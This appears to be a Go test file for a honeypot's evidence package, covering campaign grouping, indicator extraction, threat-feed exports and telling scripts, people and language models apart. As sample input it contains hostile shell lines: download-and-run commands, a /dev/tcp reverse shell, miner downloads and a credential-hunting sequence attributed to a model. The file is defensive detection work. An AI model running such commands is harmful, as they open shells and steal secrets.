package evidence

import (
	"bytes"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"net/netip"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/record"
)

var noon = time.Date(2026, 12, 24, 12, 0, 0, 0, time.UTC)

// visitor writes the events of one connection.
type visitor struct {
	c    *Casebook
	from string
	id   string
	at   time.Time
}

func (c *Casebook) comes(from, id string, at time.Time) *visitor {
	v := &visitor{c, from, id, at}
	v.does(event.Event{Kind: event.ConnOpen})
	return v
}

func (v *visitor) does(e event.Event) *visitor {
	e.Session, e.SrcIP, e.Service = v.id, netip.MustParseAddr(v.from), "ssh"
	if e.Time.IsZero() {
		e.Time = v.at
	}
	v.c.Write(e)
	return v
}

func (v *visitor) types(gap time.Duration, commands ...string) *visitor {
	for _, s := range commands {
		v.at = v.at.Add(gap)
		v.does(event.Event{Kind: event.Command, Command: s, Data: map[string]any{"status": 0, "duration_ms": 10, "cwd": "/root"}})
	}
	return v
}

func (v *visitor) goes() { v.does(event.Event{Kind: event.ConnClose}) }

func TestShape(t *testing.T) {
	for _, same := range [][2]string{
		{"cd /tmp && wget http://198.51.100.40/bins/x86_64 -O .x; chmod 777 .x; ./.x", "cd /tmp  &&  wget http://evil.example/a -O .x; chmod 777 .x; ./.x"},
		{"echo 1234 > /tmp/a", "echo 99 > /tmp/a"},
		{"curl 198.51.100.9:8080/a", "curl 203.0.113.1:81/a"},
		{"/tmp/x9f3Kq2Lm1 -o", "/tmp/b7Tq1Zp8Ws -o"},
		{"echo d41d8cd98f00b204e9800998ecf8427e", "echo 0cc175b9c0f1b6a831c399e269772661"},
	} {
		if a, b := Shape(same[0]), Shape(same[1]); a != b {
			t.Errorf("%q and %q", a, b)
		}
	}
	for _, other := range [][2]string{{"cat /etc/passwd", "cat /etc/shadow"}, {"uname -a", "uname -r"}, {"useradd -m bob", "useradd -m alice"}} {
		if Shape(other[0]) == Shape(other[1]) {
			t.Errorf("%q and %q are the same", other[0], other[1])
		}
	}
}

func FuzzShape(f *testing.F) {
	f.Add("cd /tmp && wget http://198.51.100.40/bins/x86_64 -O .x")
	f.Add("a=b=c=1:2:3://x\x00\xff")
	f.Fuzz(func(t *testing.T, s string) {
		if out := Shape(s); len(out) > 600+max(len(s), 8) || strings.ContainsAny(out, "\n\r\t") {
			t.Errorf("%q became %q", s, out)
		}
	})
}

func TestMarks(t *testing.T) {
	const xmr = "4" + "4AFFq5kSiGBoZ4NMDwYtN18obc8AemS33DBLWs3H7otXft3XjrpDtQGv7SqSsaBYBb98uNbr2VBBEt7f2wfn3RVGQBEP3A"
	for in, want := range map[string]string{
		"curl -fsSL http://198.51.100.40/a.sh|sh":                    "url http://198.51.100.40/a.sh, host 198.51.100.40",
		"bash -i >& /dev/tcp/198.51.100.41/4444 0>&1":                "host 198.51.100.41",
		"wget https://github.com/xmrig/xmrig/releases/x.tar.gz":      "url https://github.com/xmrig/xmrig/releases/x.tar.gz",
		"curl http://127.0.0.1:8080/ http://10.0.0.7/x http://box/y": "",
		"./x -u " + xmr[:95] + " -p x":                               "wallet " + xmr[:95],
		"pay 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa":                     "wallet 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa",
		"pay 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNb":                     "", // its checksum is wrong
	} {
		var got []string
		marks(&event.Event{Kind: event.Command, Command: in}, Local, func(m Mark) { got = append(got, m.Kind+" "+m.Value) })
		if s := strings.Join(got, ", "); s != want {
			t.Errorf("%s:\n%s\nwant\n%s", in, s, want)
		}
	}
	const theirs, ours = "0x1111111111111111111111111111111111111111", "0x2222222222222222222222222222222222222222"
	mine := func(host string) bool {
		return host == ours+OwnWallet || !strings.HasSuffix(host, OwnWallet) && Local(host)
	}
	var got []string
	for _, e := range []event.Event{{Kind: event.HTTPRequest, Tags: []string{"wallet-rpc"}, Data: map[string]any{"body": theirs}}, {Kind: event.Command, Command: "cast balance " + ours}, {Kind: event.Theft, Data: map[string]any{"to": ours}}, {Kind: event.Theft, Data: map[string]any{"to": theirs}}} {
		marks(&e, mine, func(m Mark) { got = append(got, m.Kind+" "+m.Value) })
	}
	if len(got) != 1 || got[0] != "wallet "+theirs {
		t.Errorf("a thief is known by %q", got)
	}
	n := 0
	small := sha256.Sum256([]byte("test"))
	for _, e := range []event.Event{{Kind: event.FileUpload, SHA256: hex.EncodeToString(small[:]), Size: 4}, {Kind: event.FileUpload, SHA256: nothing}} {
		marks(&e, Local, func(Mark) { n++ })
	}
	if n > 0 {
		t.Error("a file of four bytes joins people")
	}
}

func FuzzMarks(f *testing.F) {
	f.Add("curl http://a.example/x /dev/tcp/1.2.3.4/5 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa")
	f.Fuzz(func(t *testing.T, s string) {
		n := 0
		marks(&event.Event{Kind: event.Command, Command: s, URL: s}, Local, func(m Mark) {
			if n++; len(m.Value) > maxValue || m.Value == "" {
				t.Errorf("%+v", m)
			}
		})
		if n > perEvent {
			t.Errorf("%d marks", n)
		}
	})
}

func TestCampaignsAreJoinedByWhatTheyHaveInCommon(t *testing.T) {
	c := New()
	c.comes("198.51.100.1", "a", noon).does(event.Event{Kind: "persistence.key", Key: "SHA256:theirs"}).types(time.Second, "curl http://192.0.2.9/a.sh|sh").goes()
	c.comes("198.51.100.2", "b", noon.Add(time.Hour)).types(time.Second, "wget http://192.0.2.9/b.sh").goes()                                // the same server
	c.comes("198.51.100.3", "c", noon.Add(2*time.Hour)).does(event.Event{Kind: event.Login, Key: "SHA256:theirs", User: "root"}).goes()      // the same key
	c.comes("198.51.100.4", "d", noon.Add(3*time.Hour)).types(time.Second, "uname -a", "id", "whoami").goes()                                // what everybody does
	c.comes("198.51.100.5", "e", noon.Add(3*time.Hour)).types(time.Second, "uname -a", "id", "whoami").goes()                                // likewise
	c.comes("198.51.100.6", "f", noon.Add(4*time.Hour)).does(event.Event{Kind: event.Command, Command: "curl http://192.0.2.9/c.sh"}).goes() // again
	l := c.Campaigns(time.Time{})
	if len(l) != 1 || l[0].Sessions != 4 || l[0].Networks != 4 || !slices.Equal(l[0].Latest, []string{"a", "b", "c", "f"}) {
		t.Fatalf("%+v", l)
	}
	if id := c.Of("b"); id != l[0].ID || c.Of("d") != "" {
		t.Errorf("b belongs to %q", id)
	}
	if l[0].Line != "curl http://192.0.2.9/a.sh|sh" || !l[0].Last.After(noon.Add(3*time.Hour)) {
		t.Errorf("%+v", l[0])
	}
	// A script is known by its commands, whatever server it is told to use this time.
	for i := range 3 {
		c.comes(fmt.Sprintf("203.0.113.%d", i+1), fmt.Sprint("s", i), noon.Add(5*time.Hour)).types(time.Second, "cat /proc/cpuinfo | grep name | wc -l", "free -m | grep Mem", "ls -lh $(which ls)", fmt.Sprintf("echo %d", 1000+i)).goes()
	}
	if l = c.Campaigns(time.Time{}); len(l) != 2 || l[0].Networks != 3 || l[0].Marks[0].Kind != Script || !strings.Contains(l[0].Marks[0].Text, "cpuinfo") {
		t.Errorf("%+v", l)
	}
}

// One who has marks of two big campaigns does not make them one: he may want that.
func TestBigCampaignsStayApart(t *testing.T) {
	c := New()
	for i := range 6 {
		c.comes(fmt.Sprintf("198.51.100.%d", i+1), fmt.Sprint("s", i), noon.Add(time.Duration(i)*time.Minute)).types(time.Second, fmt.Sprintf("curl http://192.0.2.%d/a.sh", 1+i%2)).goes()
	}
	c.comes("203.0.113.1", "x", noon.Add(time.Hour)).types(time.Second, "curl http://192.0.2.1/a.sh http://192.0.2.2/a.sh").goes()
	l := c.Campaigns(time.Time{})
	if len(l) != 2 || !slices.Contains(l[0].Related, l[1].ID) || !slices.Contains(l[1].Related, l[0].ID) {
		t.Fatalf("%+v", l)
	}
}

func TestNewIsWhatNobodyHasShownBefore(t *testing.T) {
	c := New()
	c.comes("198.51.100.1", "a", noon).types(time.Second, "uname -a", "curl http://192.0.2.9/a").goes()
	c.comes("198.51.100.2", "b", noon.Add(24*time.Hour)).types(time.Second, "uname -a", "curl http://192.0.2.77/zzz").goes()
	l := c.New(noon.Add(time.Hour), 10)
	var got []string
	for _, s := range l {
		got = append(got, s.Kind+" "+s.Text)
	}
	if want := []string{"url http://192.0.2.77/zzz", "host 192.0.2.77"}; !slices.Equal(got, want) { // the shape of the command is old
		t.Errorf("%q", got)
	}
	// Somebody who makes things up does not fill the list.
	v := c.comes("198.51.100.3", "c", noon.Add(25*time.Hour))
	for i := range 500 {
		v.does(event.Event{Kind: event.HTTPRequest, Path: "/" + strings.Repeat(string(rune('a'+i%26)), 1+i/26)})
	}
	if l = c.New(noon.Add(25*time.Hour), 1000); len(l) > mayShow {
		t.Errorf("%d new things of one source", len(l))
	}
	// What came in a datagram is no evidence.
	c.Write(event.Event{Kind: event.Command, Session: "u", SrcIP: netip.MustParseAddr("198.51.100.9"), Unverified: true, Time: noon.Add(30 * time.Hour), Command: "curl http://192.0.2.99/f"})
	if l = c.New(noon.Add(29*time.Hour), 10); len(l) != 0 {
		t.Errorf("%+v", l)
	}
}

func TestNoFloodFillsTheCasebook(t *testing.T) {
	c := New()
	c.comes("198.51.100.1", "good", noon).types(time.Second, "curl http://192.0.2.9/a").goes()
	c.comes("198.51.100.2", "good2", noon).types(time.Second, "curl http://192.0.2.9/a").goes()
	c.comes("198.51.100.3", "good3", noon).types(time.Second, "curl http://192.0.2.9/a").goes()
	for i := range 6000 {
		at := noon.Add(time.Duration(i) * time.Second)
		c.comes(fmt.Sprintf("203.0.%d.%d", i/200, 1+i%200), fmt.Sprint("f", i), at).types(time.Second, fmt.Sprintf("curl http://h%d.example/a%d", i, i))
	}
	if len(c.camps) > maxCampaigns || len(c.open) > maxOpen || len(c.visits) > maxVisits || len(c.past) > maxVisits || len(c.owner) > maxCampaigns*4 {
		t.Errorf("%d campaigns, %d sessions, %d visits, %d past, %d marks", len(c.camps), len(c.open), len(c.visits), len(c.past), len(c.owner))
	}
	if c.Of("good") == "" {
		t.Error("the flood pushed out what three networks had in common")
	}
}

func TestACasebookIsTheSameAfterARestart(t *testing.T) {
	c := New()
	for i := range 3 {
		c.comes(fmt.Sprintf("198.51.100.%d", i+1), fmt.Sprint("s", i), noon.Add(time.Duration(i)*time.Hour)).types(20*time.Millisecond, "curl http://192.0.2.9/a", "id", "uname -a").goes()
	}
	var b bytes.Buffer
	if err := c.Save(&b); err != nil {
		t.Fatal(err)
	}
	d := New()
	if err := d.Load(bytes.NewReader(b.Bytes())); err != nil {
		t.Fatal(err)
	}
	if x, y := fmt.Sprintf("%+v", c.Campaigns(time.Time{})), fmt.Sprintf("%+v", d.Campaigns(time.Time{})); x != y {
		t.Errorf("%s\nbecame\n%s", x, y)
	}
	if x, y := len(c.New(time.Time{}, 50)), len(d.New(time.Time{}, 50)); x != y || x == 0 {
		t.Errorf("%d new things became %d", x, y)
	}
	if l, who := d.Visits(time.Time{}); len(l) != 3 || who[Program] != 3 {
		t.Errorf("%+v %v", l, who)
	}
	d.comes("203.0.113.9", "later", noon.Add(20*time.Hour)).types(time.Second, "curl http://192.0.2.9/a").goes()
	if x := d.Campaigns(time.Time{}); len(x) != 1 || x[0].Networks != 4 {
		t.Errorf("%+v", x)
	}
	if l := d.New(noon.Add(19*time.Hour), 9); len(l) != 0 {
		t.Errorf("new again: %+v", l)
	}
	d.Forget(noon.Add(48 * time.Hour))
	if len(d.camps)+len(d.owner)+len(d.seen)+len(d.past)+len(d.New(time.Time{}, 9)) != 0 {
		t.Error("something old is left")
	}
	for _, bad := range []string{"", "{}", `{"version":1,"seen":"AAAA"}`, `{"version":2}`, `[]`} {
		if err := New().Load(strings.NewReader(bad)); err == nil {
			t.Errorf("%q was read", bad)
		}
	}
}

func FuzzLoad(f *testing.F) {
	c := New()
	c.comes("198.51.100.1", "a", noon).types(time.Second, "curl http://192.0.2.9/a").goes()
	var b bytes.Buffer
	_ = c.Save(&b)
	f.Add(b.Bytes())
	f.Add([]byte(`{"version":1,"campaigns":[{"id":"a","marks":[{"kind":"url","value":"x"}]},{"id":"a","marks":[{"kind":"url","value":"x"}]}]}`))
	f.Fuzz(func(t *testing.T, b []byte) {
		c := New()
		if c.Load(bytes.NewReader(b)) != nil {
			return
		}
		c.comes("198.51.100.1", "z", noon).types(time.Second, "curl http://192.0.2.9/a").goes()
		c.Campaigns(time.Time{})
		c.Visits(time.Time{})
		c.Indicators(time.Time{}, nil)
		c.Forget(noon)
	})
}

func TestPublicHoldsWhatSeveralBroughtAndNothingOfOurs(t *testing.T) {
	ours := NewWords([]string{"gpu-box-77.example.lan root:Lantern-9xK2 203.0.113.200 SHA256:abcdefghijk", "shared words here"}, []string{"shared words here and there"}, nil)
	if ours.Len() == 0 || ours.In("shared words") {
		t.Fatalf("%d words", ours.Len())
	}
	bad := []string{"/x/gpu-box-77.example.lan", "/x/GPU-BOX-77.EXAMPLE.LAN/a", "/x/203.0.113.200", "/x/Lantern%2D9xK2", "/x/" + base64.StdEncoding.EncodeToString([]byte("id=gpu-box-77.example.lan;")), "/x/" + hex.EncodeToString([]byte("gpu-box-77.example.lan")), "/q/a9Fk2LmQ0zT7bX4cW1eR8"}
	c := New()
	visits := 0
	come := func(what string, networks int) {
		for i := range networks {
			visits++
			c.comes(fmt.Sprintf("11.%d.0.%d", visits%200, i+1), fmt.Sprint("v", visits), noon.Add(time.Duration(visits)*time.Minute)).types(time.Second, "curl "+what).goes()
		}
	}
	come("http://dl.evil.example/a.sh?h=gpu-box-77.example.lan", 4)
	come("http://once.example/b", 1) // a thing shown to one sensor, from one address
	come("http://twice.example/b", 2)
	for i, p := range bad {
		come(fmt.Sprintf("http://bad%d.example%s", i, p), 3)
	}
	come("http://gpu-box-77.example.lan.leak.example/x", 3)
	got := Public(c.Indicators(time.Time{}, nil), c.everything(time.Time{}), ours, func(string) ([]byte, bool) { return nil, false })
	var out bytes.Buffer
	for _, f := range Formats {
		if err := Export(&out, f[0], got); err != nil {
			t.Fatal(err)
		}
	}
	s := out.String()
	if !strings.Contains(s, `"value":"http://dl.evil.example/a.sh"`) || !strings.Contains(s, "dl.evil.example") {
		t.Errorf("what four networks brought is missing:\n%s", s)
	}
	for _, p := range append(bad, "once.example", "twice.example", "leak.example", "?h=", "2026-12-24", "campaign") {
		if strings.Contains(strings.ToLower(s), strings.ToLower(p)) {
			t.Errorf("the public list has %s:\n%s", p, s)
		}
	}
}

func TestExports(t *testing.T) {
	var s Sources
	s.Ignore = []netip.Prefix{netip.MustParsePrefix("11.2.0.0/16")}
	for _, e := range []event.Event{
		{Kind: event.Login, SrcIP: netip.MustParseAddr("11.1.1.1")}, {Kind: event.Login, SrcIP: netip.MustParseAddr("11.2.1.1")}, {Kind: event.ConnOpen, SrcIP: netip.MustParseAddr("11.3.1.1")},
		{Kind: event.Command, SrcIP: netip.MustParseAddr("11.4.1.1"), Unverified: true}, {Kind: event.Command, SrcIP: netip.MustParseAddr("10.0.0.1")}, {Kind: event.HTTPRequest, SrcIP: netip.MustParseAddr("11.5.1.1")},
	} {
		e.Time = noon
		s.Write(e)
	}
	c := New()
	c.comes("11.1.1.1", "a", noon).types(time.Second, `curl http://192.88.98.7/a http://evil.example/x";%7C|y http://evil.example/b.sh?id=1 http://evil.example/b.sh?id=2`, "wget https://github.com/xmrig/xmrig").goes()
	l := c.Indicators(time.Time{}, &s)
	var b bytes.Buffer
	if err := Export(&b, "blocklist", l); err != nil || b.String() != "11.1.1.1\n" {
		t.Errorf("the block list is %q, %v", b.String(), err)
	}
	b.Reset()
	if err := Export(&b, "stix", l); err != nil || !strings.Contains(b.String(), "[ipv4-addr:value = '11.1.1.1']") || strings.Contains(b.String(), "github") {
		t.Errorf("%v\n%s", err, b.String())
	}
	b.Reset()
	if err := Export(&b, "suricata", l); err != nil || !strings.Contains(b.String(), "alert dns") || !strings.Contains(b.String(), "[11.1.1.1]") || strings.Count(b.String(), "/b.sh") != 1 {
		t.Errorf("%v\n%s", err, b.String())
	}
	if err := Export(&b, "csv", l); err == nil {
		t.Error("a format that is not there")
	}
}

// These are three ways of doing the same thing, as they were seen: a loop, a language model with a shell, and a person.
func TestJudge(t *testing.T) {
	seen := func(gaps []float64, commands ...string) (l []act) {
		at := noon
		for i, s := range commands {
			at = at.Add(time.Duration(gaps[i%len(gaps)] * float64(time.Second)))
			l = append(l, act{At: at, Took: 30 * time.Millisecond, Command: s, TTY: true})
		}
		return l
	}
	hand := Keys{Strokes: 96, Pace: 140 * time.Millisecond, Uneven: true, Repairs: 7, Recalls: 3}
	typo := seen([]float64{4, 9, 2, 31, 6}, "ls -la", "nvidia-sim", "nvidia-smi", "cd /raid", "ls")
	typo[1].Failed, typo[1].Unknown = true, true
	model := seen([]float64{5, 7, 6, 11, 4}, `echo "=== System ==="; uname -a; echo "=== GPU ==="; nvidia-smi 2>/dev/null | head -20`, `ls -la /root/.ssh 2>/dev/null || echo "no ssh directory"`,
		`cat /etc/os-release | head -5; echo "---"; df -h 2>/dev/null | head -15`, `find / -name "*.env" -type f 2>/dev/null | head -30`, `for f in /root/.aws/credentials /root/.netrc; do echo "--- $f"; cat "$f" 2>/dev/null; done`)
	loop := seen([]float64{0.03}, "enable", "system", "shell", "sh", "/bin/busybox ECCHI", "cat /proc/mounts")
	for name, c := range map[string]struct {
		v    Verdict
		want string
	}{
		"a loop":                      {judge(loop, Keys{}, nil, 1, 0), Program},
		"one command":                 {judge(loop[:1], Keys{}, []string{"SSH-2.0-Go"}, 1, 0), Program},
		"a loop that a model wrote":   {judge(seen([]float64{0.05}, model[0].Command, model[1].Command, model[2].Command), Keys{}, nil, 1, 0), Program},
		"a loop with a pause":         {judge(seen([]float64{5}, "id", "w", "uname -a", "free -m", "df", "ls", "ps"), Keys{}, nil, 1, 0), Program},
		"a person":                    {judge(typo, hand, []string{"SSH-2.0-OpenSSH_9.6"}, 1, 0), Person},
		"a person without recording":  {judge(typo, Keys{}, nil, 1, 0), Person},
		"a language model":            {judge(model, Keys{Whole: 5}, []string{"SSH-2.0-OpenSSH_9.6"}, 1, 0), Machine},
		"a language model, by a name": {judge(model[:2], Keys{}, []string{"claude-code/2.1"}, 1, 0), Machine},
		"hard to say":                 {judge(seen([]float64{0.7, 3}, "id", "w", "ls"), Keys{}, nil, 1, 0), Unsure},
	} {
		if c.v.Who != c.want || c.v.Score < 0 || c.v.Score > 99 || len(c.v.Reasons) == 0 {
			t.Errorf("%s is taken for %+v", name, c.v)
		}
	}
}

func TestTyping(t *testing.T) {
	play := func(l ...record.Event) Keys {
		return Typing(func(yield func(record.Event, error) bool) {
			for _, e := range l {
				if !yield(e, nil) {
					return
				}
			}
		})
	}
	var hand []record.Event
	at := 0.0
	for i, c := range "nvidia-sni\x7f\x7fmi\rls -la /raid\r" {
		at += 0.08 + 0.05*float64(i*7%5)
		hand = append(hand, record.Event{Time: at, Kind: "i", Data: string(c)}, record.Event{Time: at, Kind: "o", Data: string(c)})
	}
	if k := play(hand...); k.Strokes < 25 || k.Repairs != 2 || !k.Uneven || k.Whole != 0 || k.Pace < 80*time.Millisecond || k.Pace > 300*time.Millisecond {
		t.Errorf("%+v", k)
	}
	if k := play(record.Event{Time: 1, Kind: "i", Data: "uname -a\r"}, record.Event{Time: 2, Kind: "i", Data: "id\r"}); k.Whole != 2 || k.Strokes != 0 {
		t.Errorf("%+v", k)
	}
}

func TestOnlyWhatSomebodyTypedIsPublic(t *testing.T) {
	for _, s := range []string{"/x.sh", "/bins/mirai.x86_64", "/bot.mipsel", "/a/armv7l", "/xmrig-6.21.0-linux-static-x64.tar.gz", "cdn.example.net", "pool2.example.com", "198.51.100.7", "/~bob/run.sh", ""} {
		if !ordinary(s) {
			t.Errorf("%q is not in the public list", s)
		}
	}
	for _, s := range []string{
		"/aGVsbG8gd29ybGQgdGhpcw", "/c2VjcmV0", "/AKIAIOSFODNN7EXAMPLE", "/kube-proxy-49trq", "/coredns-p4gjx8zrsb-6cv88", "/gw-0007a6", "/amara.larsen143",
		"/28hQ6aABgw_pmCqKMahw", "/x/%2e", "/a b", "5f4dcc3b5aa7.example.net", "/10-20-30-4000", "/k=v",
	} {
		if ordinary(s) {
			t.Errorf("%q is in the public list", s)
		}
	}
}

func FuzzReadings(f *testing.F) {
	for _, s := range []string{"aGVsbG8gd29ybGQ", "68656c6c6f", "%41%42", "/x/aGk=/y", "a%2"} {
		f.Add(s)
	}
	x := NewWords([]string{"correct-horse"}, nil, nil)
	f.Fuzz(func(t *testing.T, s string) {
		if len(s) > 4096 {
			return
		}
		ordinary(s)
		x.In(s)
		if !x.In(s + " correct-horse") {
			t.Fatalf("%q hides a word", s)
		}
	})
}
